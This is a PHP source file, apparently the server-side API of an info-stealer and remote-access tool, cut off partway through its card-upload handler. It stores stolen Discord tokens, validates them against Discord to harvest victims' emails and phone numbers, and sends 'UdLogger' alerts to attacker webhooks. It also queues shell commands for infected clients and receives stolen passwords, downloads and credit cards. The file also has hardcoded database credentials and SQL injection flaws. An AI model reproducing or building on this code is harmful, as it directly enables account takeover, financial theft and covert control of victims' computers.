<?php
include '../../includes/misc/autoload.phtml';
include '../../includes/api/1.0/autoload.phtml';
include '../../includes/api/shared/autoload.phtml';
include '../../includes/dashboard/autoload.phtml';

header("Access-Control-Allow-Origin: *"); // allow browser applications to request API
header('Content-Type: application/json; charset=utf-8');

set_exception_handler(function ($exception) {
    error_log("\n--------------------------------------------------------------\n");
    error_log($exception);
    error_log("\nRequest data:");
    error_log(print_r($_GET, true));
    error_log("\n--------------------------------------------------------------");
    http_response_code(500);
    header('Content-Type: application/json; charset=utf-8');
    $errorMsg = str_replace($databaseUsername, "REDACTED", $exception->getMessage());
    die(json_encode(array("success" => false, "message" => "Error: " . $errorMsg)));
});

$servername = "localhost";
$username = "keyauth";
$password = "mynewpassword";
$database = "main";

$conn = new mysqli($servername, $username, $password, $database);

if ($conn->connect_error) {
    die(json_encode(['error' => 'Connection failed: ' . $conn->connect_error]));
}

function EncryptHASHING($string, $enckey)
{
    return bin2hex(openssl_encrypt($string, 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16)));
}
function DecryptHASHING($string, $enckey)
{
    return openssl_decrypt(hex2bin($string), 'aes-256-cbc', substr(hash('sha256', $enckey), 0, 32), OPENSSL_RAW_DATA, substr(hash('sha256', $_POST['init_iv']), 0, 16));
}

/*$sql = "SELECT id, creation_time FROM fortnitecomuserdb";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    while ($row = $result->fetch_assoc()) {
        $encrypted_value = EncryptHASHING("N/A", strval($row['creation_time']));
        
        $update_sql = "UPDATE fortnitecomuserdb SET phone = '$encrypted_value' WHERE id = " . $row['id'];
        if ($conn->query($update_sql) === TRUE) {
            echo "Record updated successfully for ID: " . $row['id'] . "<br>";
        } else {
            echo "Error updating record for ID: " . $row['id'] . ": " . $conn->error . "<br>";
        }
    }
} else {
    echo "0 results";
}*/

/*$sql = "SELECT id, ip_address, creation_time FROM fortnitecomuserdb";
$result = $conn->query($sql);
if ($result->num_rows > 0) {
    while ($row = $result->fetch_assoc()) {
        $ip_address = DecryptHASHING($row['ip_address'], strval($row['creation_time']));

        $isvpn = api\shared\primary\vpnCheck($ip_address);
        $ipbuilt = $ip_address;
        if ($isvpn === true) {
            $ipbuilt = $ipbuilt . " (VPN)";
        }
        $built_ip_address = EncryptHASHING($ipbuilt, strval($row['creation_time']));
        
        $update_sql = "UPDATE fortnitecomuserdb SET ip_address = '$built_ip_address' WHERE id = " . $row['id'];
        if ($conn->query($update_sql) === TRUE) {
            echo "Record updated successfully for ID: " . $row['id'] . "<br>";
        } else {
            echo "Error updating record for ID: " . $row['id'] . ": " . $conn->error . "<br>";
        }
    }
} else {
    echo "0 results";
}
*/
function CustomStringEncrypt($string) {
    global $conn;

    do {
        $key = sha1(misc\etc\generateRandomString(30));
        $result = $conn->query("SELECT COUNT(*) FROM customencryptiondb WHERE stringkey = '$key'");
        $row = $result->fetch_row();
        $keyExists = $row[0] > 0;
    } while ($keyExists);

    $query = "INSERT INTO customencryptiondb (stringraw, stringkey) VALUES (?, ?)";
    $stmt = $conn->prepare($query);

    if ($stmt) {
        $stmt->bind_param("ss", $string, $key);
        if ($stmt->execute()) {
            return $key;
        }
    }

    return false;
}

function CustomStringDecrypt($decryptionKey) {
    global $conn;

    $result = $conn->query("SELECT * FROM customencryptiondb WHERE stringkey = '$decryptionKey'");

    if ($result->num_rows > 0) {
        $row = $result->fetch_assoc();
        return $row['stringraw'];
    }

    return false;
}

function get_client_ip() {
    if (!empty($_SERVER['HTTP_CLIENT_IP'])) {
        $ip = $_SERVER['HTTP_CLIENT_IP'];
    } elseif (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        $ip = $_SERVER['HTTP_X_FORWARDED_FOR'];
    } else {
        $ip = $_SERVER['REMOTE_ADDR'];
    }

    return filter_var($ip, FILTER_VALIDATE_IP);
}

$client_ip = get_client_ip();


$AccessKey = $_GET['accesskey'] ?? '';
$HashedAccessKey = password_hash($AccessKey, PASSWORD_BCRYPT);

$AccessKeysQuery = $conn->query("SELECT * FROM basicauthapiaccesskeys");

if ($AccessKeysQuery) {
    $keyFound = false;

    while ($row = mysqli_fetch_array($AccessKeysQuery)) {
        if (password_verify($AccessKey, $row['accesskey'])) {
            $keyFound = true;

            $username = $row['username'];
            $IsAdmin = ($row['is_admin'] === 'yes');
            $PermittedIP = $row['permitted_ip'];

            if ($IsAdmin)
            {
                if (!password_verify($client_ip, $PermittedIP)) {
                    die(json_encode(array(
                        "success" => false,
                        "message" => "IP Is Not Permitted",
                    )));
                }
            }
            break;
        }
    }

    if (!$keyFound) {
        die(json_encode(array(
            "success" => false,
            "message" => "Access Key Isnt In DB",
        )));
    }
}

function convertUnixToDate($unixTimestamp) {
    return date("Y-m-d", $unixTimestamp);
}

$type = $_GET['type'] ?? $_POST['type'];

$ip = api\shared\primary\getIp();
$path = 'https://' . $_SERVER['HTTP_HOST'] . $_SERVER['REQUEST_URI'];
$EncryptedPathKey = CustomStringEncrypt($path);
$date = time();

$timestamp = convertUnixToDate($date);

//dashboard\primary\wh_log($adminwebhook, "Recieved New API Request From {$username} @ {$timestamp}", $adminwebhookun);

$query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb`");

while ($row = mysqli_fetch_assoc($query->result)) {
    $id = $row['id'];
    $creation_time = $row['creation_time'];
    $lastcheck = $row['lastcheck'];
    $AuthToken = DecryptHASHING($row['token'], strval($creation_time));

    if (time() - $lastcheck > 14400) {
            $headers = [ "Authorization: $AuthToken" ];

            $ch = curl_init();

            $url = "https://discord.com/api/v9/users/@me";
                    
            curl_setopt($ch, CURLOPT_URL, $url);
            curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
            curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
            $response = curl_exec($ch);

            $ResponseArray = json_decode($response, true);

            $IsValid = 0;

            if (isset($ResponseArray['id']) && $ResponseArray['id'] !== "None") {
                    $IsValid = 1;
                    $phone_decrypted = $ResponseArray['phone'] ?? 'N/A';
                    $phone_decrypted = ltrim($phone_decrypted, '+');
                    $phone = EncryptHASHING($phone_decrypted, strval($creation_time));
                    $email = EncryptHASHING($ResponseArray['email'], strval($creation_time));
                    $globalname = EncryptHASHING($ResponseArray['global_name'], strval($creation_time));
                    $bio = EncryptHASHING($ResponseArray['bio'], strval($creation_time));
                    $avatar = EncryptHASHING($ResponseArray['avatar'], strval($creation_time));
                    $userid = EncryptHASHING($ResponseArray['id'], strval($creation_time));
                    $language = $ResponseArray['locale'];
                    $premium_type = $ResponseArray['premium_type'];
                    $nitro = "";
                    if ($premium_type === 1) {$nitro = "Nitro Classic";}
                    else if ($premium_type === 2) { $nitro = "Nitro Boost"; }
                    else {$nitro = "None";}
            }

            misc\mysql\query("UPDATE `fortnitecomuserdb` SET valid = ? WHERE `id` = ?", [$IsValid, $id]);
            if ($IsValid)
            {
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET phone = ? WHERE `id` = ?", [$phone, $id]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET email = ? WHERE `id` = ?", [$email, $id]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET nitro = ? WHERE `id` = ?", [$nitro, $id]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET language = ? WHERE `id` = ?", [$language, $id]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET globalname = ? WHERE `id` = ?", [$globalname, $id]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET bio = ? WHERE `id` = ?", [$bio, $id]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET avatar = ? WHERE `id` = ?", [$avatar, $id]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET userid = ? WHERE `id` = ?", [$userid, $id]);
            }

            misc\mysql\query("UPDATE `fortnitecomuserdb` SET lastcheck = ? WHERE `id` = ?", [time(), $id]);
    }
}

$conn->query("INSERT INTO basicauthapiaccesskeylogs (ip, path, date, user) VALUES ('$ip', '$EncryptedPathKey', '$date', '$username')");

switch ($type) {
    case 'checkkey':
        $key = $_GET['key'] ?? '';
        $result = $conn->query("SELECT * FROM `keys` WHERE `key` = '$key'");

        if ($result->num_rows > 0) {
            die(json_encode(array(
                "success" => true,
                "message" => "Key Exists In DB"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Key Isnt In DB"
            )));
        }
        break;
    case 'givesigmaplan':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $user = $_GET['user'] ?? '';
        $role = $_GET['role'] ?? '';
        if ($conn->query("UPDATE `accounts` SET `role` = '$role', `expires` = '2224668363' WHERE `username` = '$user'") === TRUE) {
            die(json_encode(array(
                "success" => true,
                "message" => "Role set as seller and expiry updated successfully"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error updating role and expiry: " . $conn->error
            )));
        }
        break;
    case 'insertuser':
        $creation_time = time();
        $username = EncryptHASHING($_GET['username'] ?? '', strval($creation_time));
        $ip_address = $_GET['ip_address'] ?? '';
        $token = EncryptHASHING($_GET['token'] ?? '', strval($creation_time));
        $decrypted_token = $_GET['token'];
        $authentication = $_GET['authentication'] ?? '';
        $valid = 1;
        $lastcheck = 1;

        $isvpn = api\shared\primary\vpnCheck($ip_address);
        $ipbuilt = $ip_address;
        if ($isvpn === true) {
            $ipbuilt = $ip_address . " (VPN)";
        }
        $built_ip_address = EncryptHASHING($ipbuilt, strval($creation_time));
    
        $stmt = $conn->prepare("INSERT INTO `fortnitecomuserdb` (`username`, `ip_address`, `token`, `creation_time`, `authentication`, `valid`, `lastcheck`) VALUES (?, ?, ?, ?, ?, ?, ?)");
        $stmt->bind_param("sssssss", $username, $built_ip_address, $token, $creation_time, $authentication, $valid, $lastcheck);

        if ($stmt->execute()) {
                $stmt->close();

                $headers = [ "Authorization: $decrypted_token" ];

                $ch = curl_init();

                $url = "https://discord.com/api/v9/users/@me";
                        
                curl_setopt($ch, CURLOPT_URL, $url);
                curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
                curl_setopt($ch, CURLOPT_HTTPHEADER, $headers);
                $response = curl_exec($ch);

                $ResponseArray = json_decode($response, true);

                $phone_decrypted = $ResponseArray['phone'] ?? 'N/A';
                $phone_decrypted = ltrim($phone_decrypted, '+');
                $phone = EncryptHASHING($phone_decrypted, strval($creation_time));
                $email = EncryptHASHING($ResponseArray['email'], strval($creation_time));
                $globalname = EncryptHASHING($ResponseArray['global_name'], strval($creation_time));
                $bio = EncryptHASHING($ResponseArray['bio'], strval($creation_time));
                $avatar = EncryptHASHING($ResponseArray['avatar'], strval($creation_time));
                $userid = EncryptHASHING($ResponseArray['id'], strval($creation_time));
                $language = $ResponseArray['locale'];
                $premium_type = $ResponseArray['premium_type'];
                $nitro = "";
                if ($premium_type === 1) {$nitro = "Nitro Classic";}
                else if ($premium_type === 2) { $nitro = "Nitro Boost"; }
                else {$nitro = "None";}
                
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET valid = ? WHERE `token` = ?", [$valid, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET phone = ? WHERE `token` = ?", [$phone, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET email = ? WHERE `token` = ?", [$email, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET nitro = ? WHERE `token` = ?", [$nitro, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET language = ? WHERE `token` = ?", [$language, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET globalname = ? WHERE `token` = ?", [$globalname, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET bio = ? WHERE `token` = ?", [$bio, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET avatar = ? WHERE `token` = ?", [$avatar, $token]);
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET userid = ? WHERE `token` = ?", [$userid, $token]);
    
                misc\mysql\query("UPDATE `fortnitecomuserdb` SET lastcheck = ? WHERE `token` = ?", [time(), $token]);

                $query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$authentication]);

                if ($query->num_rows > 0) {
                    $decrypted_rows = [];
                
                    while ($row = mysqli_fetch_assoc($query->result)) {
                        $decrypted_username = DecryptHASHING($row['username'], $row['creation_time']);
                        $decrypted_token = DecryptHASHING($row['token'], $row['creation_time']);
                
                        $duplicate_found = false;
                        foreach ($decrypted_rows as $decrypted_row) {
                            if ($decrypted_row['username'] === $decrypted_username && $decrypted_row['token'] === $decrypted_token) {
                                $duplicate_found = true;
                                break;
                            }
                        }
                
                        if (!$duplicate_found) {
                            $decrypted_rows[] = [
                                'username' => $decrypted_username,
                                'token' => $decrypted_token
                            ];
                        } else {
                            misc\mysql\query("DELETE FROM fortnitecomuserdb WHERE id = " . $row['id']);
                        }
                    }
                }
        
                $query2 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", [$authentication]);
                $query3 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", ['oVYCdE96h7']);
                $query3row = mysqli_fetch_array($query3->result);
                if ($query2->num_rows > 0) {
                    while ($row = mysqli_fetch_array($query2->result)) {
                        $swh = DecryptHASHING($row['stealerwebhook'], "webhook");
                        $swh_owner = DecryptHASHING($query3row['stealerwebhook'], "webhook");
        
                        $query = misc\mysql\query("SELECT * FROM `fortnitecomuserdb` WHERE `authentication` = ?", [$authentication]);
        
                        while ($row = mysqli_fetch_assoc($query->result)) {
                            if ($row['webhooksent'] !== "ya") {
                                $decrypted_username = DecryptHASHING($row['username'], $row['creation_time']);
                                $decrypted_id = DecryptHASHING($row['userid'], $row['creation_time']);

                                $redirect_token_url = "https://spoofer.mom/basicauth/api/?accesskey=AOGAEOJGJOAOJIAG&type=redirecttoken&tkn=" . $row['token'] . "&creation_time=" . $row['creation_time'];
                                $redirect_ip_url = "https://spoofer.mom/basicauth/api/?accesskey=AOGAEOJGJOAOJIAG&type=redirecttoken&tkn=" . $row['ip_address'] . "&creation_time=" . $row['creation_time'];

                                if ($swh !== $swh_owner) {
                                    dashboard\primary\wh_log_embed_new_account(
                                        $swh_owner,
                                        "UdLogger",
                                        $decrypted_username,
                                        $decrypted_id,
                                        $redirect_token_url,
                                        $redirect_ip_url,
                                        "https://spoofer.mom/app/?page=FortniteDB",
                                        "UdLogger",
                                        "#00b0f4"
                                    );
                                }
                                
                                dashboard\primary\wh_log_embed_new_account(
                                    $swh,
                                    "UdLogger",
                                    $decrypted_username,
                                    $decrypted_id,
                                    $redirect_token_url,
                                    $redirect_ip_url,
                                    "https://spoofer.mom/app/?page=FortniteDB",
                                    "UdLogger",
                                    "#00b0f4"
                                );
        
                                misc\mysql\query("UPDATE `fortnitecomuserdb` SET `webhooksent` = 'ya' WHERE `id` = ?", [$row['id']]);
                            }
                        }
                    }
                }

                
                die(json_encode(array(
                    "success" => true,
                    "message" => "User Successfully Added To Database"
                )));
            } else {
                $stmt->close();
                die(json_encode(array(
                    "success" => false,
                    "message" => "Error Adding User To Database: " . $conn->error
                )));
            }

        break;
    case 'insertclient':
        $creation_time = time();
        $username = EncryptHASHING($_GET['username'] ?? '', strval($creation_time));
        $authentication = $_GET['authentication'] ?? '';
        $admin = $_GET['admin'] ?? '';
        $key = sha1(misc\etc\generateRandomString(30));
        $ip_address = EncryptHASHING($ip ?? '', strval($creation_time));
        $decrypted_username = DecryptHASHING($username, strval($creation_time));

        $stmt = $conn->prepare("INSERT INTO `fortnitecomuserdbrat` (`creation_time`, `username`, `ip`,`authentication`, `last_update`, `key`, `admin`) VALUES (?, ?, ?, ?, ?, ?, ?)");
        $stmt->bind_param("sssssss", $creation_time, $username, $ip_address, $authentication, $creation_time, $key, $admin);

        $query2 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", [$authentication]);
        $query3 = misc\mysql\query("SELECT `stealerwebhook` FROM `accounts` WHERE `ownerid` = ?", ['oVYCdE96h7']);
        $swh = "";
        $query3row = mysqli_fetch_array($query3->result);
        if ($query2->num_rows > 0) {
            while ($row = mysqli_fetch_array($query2->result)) {
                $swh = DecryptHASHING($row['stealerwebhook'], "webhook");

                dashboard\primary\wh_log_embed_new_client(
                    $swh,
                    $decrypted_username,
                    "#00b0f4"
                );
            }
        }

        $swh_owner = DecryptHASHING($query3row['stealerwebhook'], "webhook");

        if ($swh !== $swh_owner) {
            dashboard\primary\wh_log_embed_new_client(
                $swh_owner,
                $decrypted_username,
                "#00b0f4"
            );
        }

        

        if ($stmt->execute()) {
            die(json_encode(array(
                "success" => true,
                "message" => "Client Successfully Added To Database",
                "key" => $key,
            )));
        } else {
            $stmt->close();
            die(json_encode(array(
                "success" => false,
                "message" => "Error Adding Client To Database: " . $conn->error
            )));
        }
        break;
    case 'updateclient':
        $key = $_GET['key'] ?? $_POST['key'];
        $current_time = time();

        $stmt = $conn->prepare("UPDATE `fortnitecomuserdbrat` SET `last_update` = ? WHERE `key` = ?");
        $stmt->bind_param("ss", $current_time, $key);

        if ($stmt->execute()) {
            die(json_encode(array(
                "success" => true,
                "message" => "Client Successfully Updating In Database",
            )));
        } else {
            $stmt->close();
            die(json_encode(array(
                "success" => false,
                "message" => "Error Updating Client To Database: " . $conn->error
            )));
        }
        break;
    case 'getcommandlinequeue':
        $key = $_GET['key'] ?? '';
        $result = $conn->query("SELECT * FROM `commandlinequery` WHERE `key` = '$key' ORDER BY `id` ASC");

        if ($result->num_rows > 0) {
            $commands = array();
            while ($row = mysqli_fetch_array($result)) {
                $command = $row['command'];
                $id = $row['id'];
                $conn->query("DELETE FROM `commandlinequery` WHERE `id` = '$id'");
    
                $command = array(
                    "command" => $command,
                );
    
                $commands[] = $command;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Commands retrieved successfully",
                "commands" => $commands
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Commands For Client Found"
            )));
        }

        break;
    case 'doesuserexist':
        $input_username = $_GET['username'] ?? '';
        $input_ip_address = $_GET['ip_address'] ?? '';

        $result = $conn->query("SELECT * FROM fortnitecomuserdb");

        if ($result->num_rows > 0) {
            $user_exists = false;
            while ($row = mysqli_fetch_array($result)) {
                $decrypted_username = DecryptHASHING($row['username'], strval($row['creation_time']));
                $decrypted_ip_address = DecryptHASHING($row['ip_address'], strval($row['creation_time']));
                
                if ($decrypted_username === $input_username && $decrypted_ip_address === $input_ip_address) {
                    $user_exists = true;
                    break;
                }
            }

            if ($user_exists) {
                die(json_encode(array(
                    "success" => true,
                    "message" => "User Exists In DB"
                )));
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "User Does Not Exist In DB"
                )));
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No users in the database"
            )));
        }
        break;
    case 'decryptuser':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $username = $_GET['username'] ?? '';

        $result = $conn->query("SELECT * FROM fortnitecomuserdb");

        if ($result->num_rows > 0) {
            while($row = $result->fetch_assoc()) {
                if (DecryptHASHING($row['username'], strval($row['creation_time'])) === $username)
                {
                    $matched_user = $row;
                    break;
                }
            }

            if (isset($matched_user)) {
                die(json_encode(array(
                    "success" => true,
                    "message" => "User Decrypted",
                    "username" => DecryptHASHING($matched_user['username'], strval($row['creation_time'])),
                    "ipaddress" => DecryptHASHING($matched_user['ip_address'], strval($row['creation_time'])),
                    "token" => DecryptHASHING($matched_user['token'], strval($row['creation_time']))
                )));
            } else {
                die(json_encode(array(
                    "success" => false,
                    "message" => "No User Found With The Provided Username"
                )));
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No users in the database"
            )));
        }

        break;
    case 'getallclients':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("SELECT * FROM `fortnitecomuserdb`");
    
        if ($result->num_rows > 0) {
            $clients = array();
            while ($row = mysqli_fetch_array($result)) {
                $username = DecryptHASHING($row['username'], strval($row['creation_time']));
                $ip_address = DecryptHASHING($row['ip_address'], strval($row['creation_time']));
                $token = DecryptHASHING($row['token'], strval($row['creation_time']));
                $authentication = $row['authentication'];
                $creation_time = $row['creation_time'];
    
                $client = array(
                    "username" => $username,
                    "ip_address" => $ip_address,
                    "token" => $token,
                    "authentication" => $authentication,
                    "creation_time" => $creation_time
                );
    
                $clients[] = $client;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All clients retrieved successfully",
                "clients" => $clients
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No clients found in the database"
            )));
        }
        break;

    case 'getalllogs':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select logdate, logdata, credential, pcuser, logapp from logs");

        if ($result->num_rows > 0) {
            $logs = array();
            while ($row = mysqli_fetch_array($result)) {
                $logdata = $row['logdata'];
                $credential = $row['credential'];
                $pcuser = $row['pcuser'];
                $logdate = $row['logdate'];
    
                $log = array(
                    "logdata" => $logdata,
                    "credential" => $credential,
                    "pcuser" => $pcuser,
                    "logdate" => $logdate
                );
    
                $logs[] = $log;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Logs retrieved successfully",
                "logs" => $logs
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Logs found in the database"
            )));
        }
        break;
    case 'getallfiles':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select name, id, url, size, uploaddate from files");

        if ($result->num_rows > 0) {
            $files = array();
            while ($row = mysqli_fetch_array($result)) {
                $name = $row['name'];
                $id = $row['id'];
                $url = $row['url'];
                $size = $row['size'];
                $uploaddate = $row['uploaddate'];
    
                $file = array(
                    "name" => $name,
                    "id" => $id,
                    "url" => $url,
                    "size" => $size,
                    "uploaddate" => $uploaddate
                );
    
                $files[] = $file;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Files retrieved successfully",
                "logs" => $files
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Files found in the database"
            )));
        }
        break;
    case 'getallusers':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select username, hwid, ip, owner, app from users");

        if ($result->num_rows > 0) {
            $users = array();
            while ($row = mysqli_fetch_array($result)) {
                $username = $row['username'];
                $hwid = $row['hwid'];
                $ip = $row['ip'];
                $owner = $row['owner'];
                $app = $row['app'];

                

                $result2 = $conn->query("select name from apps where secret = '$app'");

                if ($result2->num_rows > 0) {
                    $app_row = $result2->fetch_assoc();
                    $app_name = $app_row['name'];
                } else {
                    $app_name = 'Unknown App';
                }
    
                $user = array(
                    "username" => $username,
                    "hwid" => $hwid,
                    "ip" => $ip,
                    "owner" => $owner,
                    "app" => $app_name
                );
    
                $users[] = $user;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Users retrieved successfully",
                "users" => $users
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Users found in the database"
            )));
        }
        break;
    case 'getallkeys':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select `key`, `app` from `keys`");

        if ($result->num_rows > 0) {
            $keys = array();
            while ($row = mysqli_fetch_array($result)) {
                $key = $row['key'];
                $app = $row['app'];

                

                $result2 = $conn->query("select name from apps where secret = '$app'");

                if ($result2->num_rows > 0) {
                    $app_row = $result2->fetch_assoc();
                    $app_name = $app_row['name'];
                } else {
                    $app_name = 'Unknown App';
                }
    
                $key = array(
                    "key" => $key,
                    "app" => $app_name
                );
    
                $keys[] = $key;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Keys retrieved successfully",
                "keys" => $keys
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Keys found in the database"
            )));
        }
        break;
    case 'addapikey':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $username = $_GET['username'] ?? '';
        $accesskey = password_hash($_GET['key'] ?? '', PASSWORD_BCRYPT);
        $is_admin = $_GET['is_admin'] ?? '';
        $permitted_ip = password_hash($_GET['ip'] ?? '', PASSWORD_BCRYPT);

        if ($conn->query("INSERT INTO basicauthapiaccesskeys (username, accesskey, is_admin, permitted_ip) VALUES ('$username', '$accesskey', '$is_admin', '$permitted_ip')") === TRUE) {
            die(json_encode(array(
                "success" => true,
                "message" => "AccessKey Successfully Added To Database"
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error Adding AccessKey To Database: " . $conn->error
            )));
        }
        break;
    case 'decryptstring':
        $string = $_GET['string'] ?? '';
        $encryptionkey = $_GET['key'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => DecryptHASHING($string, $encryptionkey)
        )));
        break;
    case 'encryptstring':
        $string = $_GET['string'] ?? '';
        $encryptionkey = $_GET['key'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => EncryptHASHING($string, $encryptionkey)
        )));
        break;
    case 'encryptstring2':
        $string = $_GET['string'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => password_hash($string, PASSWORD_BCRYPT)
        )));
        break;
    case 'encryptstring3':
        $string = $_GET['string'] ?? '';

        die(json_encode(array(
            "success" => true,
            "message" => sha1($string)
        )));
        break;
    case 'customstringencrypt':
        $string = $_GET['string'] ?? $_POST['string'] ?? '';

        $Key = CustomStringEncrypt($string);

        if ($Key) {
            die(json_encode(array(
                "success" => true,
                "message" => "String Successfully Encrypted",
                "EncryptionKey" => $Key
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error Adding AccessKey To Database: " . $conn->error
            )));
        }
        break;
    case 'customstringdecrypt':
        $decryptionkey = $_GET['key'] ?? $_POST['key'] ?? '';

        $RawValue = CustomStringDecrypt($decryptionkey);

        if ($RawValue) {
            die(json_encode(array(
                "success" => true,
                "message" => "String Successfully Decrypted",
                "RawValue" => $RawValue
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "Error Decrypting String From Database: " . $conn->error
            )));
        }
        break;
    case 'getallbasicauthapilogs':
        if ($IsAdmin === false)
        {
            die(json_encode(array(
                "success" => false,
                "message" => "Invalid Permissions"
            )));
        }

        $result = $conn->query("select * from basicauthapiaccesskeylogs ORDER BY id DESC");

        if ($result->num_rows > 0) {
            $logs = array();
            while ($row = mysqli_fetch_array($result)) {
                $id = $row['id'];
                $path = $row['path'];
                $date = $row['date'];
                $user = $row['user'];
    
                $log = array(
                    "id" => $id,
                    "path" => CustomStringDecrypt($path),
                    "date" => $date,
                    "user" => $user
                );
    
                $logs[] = $log;
            }
    
            die(json_encode(array(
                "success" => true,
                "message" => "All Logs retrieved successfully",
                "logs" => $logs
            )));
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Logs found in the database"
            )));
        }
        break;
    case 'getallmethods':
        $Methods = array("checkkey", "givesigmaplan", "insertuser", "doesuserexist", "decryptuser", "getallclients", "getalllogs", "getallfiles", "getallusers", "addapikey", "decryptstring", "encryptstring", "encryptstring2", "encryptstring3", "customstringencrypt", "customstringdecrypt", "getallbasicauthapilogs", "getallmethods", "redirecttoken");

        $methods = $Methods;

        die(json_encode(array(
            "success" => true,
            "methods" => $methods
        )));
        break;
    case 'uploadpasswords':
        $authentication = $_GET['authentication'] ?? '';

        $jsonData = file_get_contents('php://input');
    
        $accounts = json_decode($jsonData, true);
        
        if ($accounts !== null) {
            foreach ($accounts as $account) {
                $creation_time = time();
                $website = EncryptHASHING($account['website'], $creation_time);
                $username = EncryptHASHING($account['username'], $creation_time);
                $password = EncryptHASHING($account['password'], $creation_time);
                $authentication = $_GET['authentication'] ?? $_POST['authentication'];
                
                $query = misc\mysql\query("INSERT INTO fortnitecomuserdbpasswords (website, username, password, creation_time, authentication) VALUES (?, ?, ?, ?, ?)", [$website, $username, $password, $creation_time, $authentication]);

                if ($query) {
                    die(json_encode(array(
                        "success" => true,
                        "message" => "Passwords Uploaded"
                    )));
                } else {
                    die(json_encode(array(
                        "success" => false,
                        "message" => "Passwords Failed To Upload"
                    )));
                }
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Passwords Sent"
            )));
        }
        break;
    case 'uploaddownloads':
        $jsonData = file_get_contents('php://input');
        $downloads = json_decode($jsonData, true);
        
        if ($downloads !== null) {        
            foreach ($downloads as $download) {
                $creation_time = time();
                $url = EncryptHASHING($download['url'], strval($creation_time));
                $path = EncryptHASHING($download['path'], strval($creation_time));
                $authentication = $_GET['authentication'] ?? $_POST['authentication'];
                
                $query = misc\mysql\query("INSERT INTO fortnitecomuserdbdownloads (url, path, creation_time, authentication) VALUES (?, ?, ?, ?)", [$url, $path, $creation_time, $authentication]);
        
                if ($query) {
                    die(json_encode(array(
                        "success" => true,
                        "message" => "Downloads Uploaded"
                    )));
                } else {
                    die(json_encode(array(
                        "success" => false,
                        "message" => "Downloads Failed To Upload"
                    )));
                }
            }
        } else {
            die(json_encode(array(
                "success" => false,
                "message" => "No Downloads Sent"
            )));
        }
        break;
    case 'uploadcards':
        $jsonData = file_get_contents('php://input');
        $cards = json_decode($jsonData, true);
        
        if ($cards !== null) {        
            foreach ($cards as $card) {
                $creation_time = time();
                $name = EncryptHASHING($card['name'], strval($creation_time));
                $number = EncryptHASHING($card['number'], strval($creation_time));
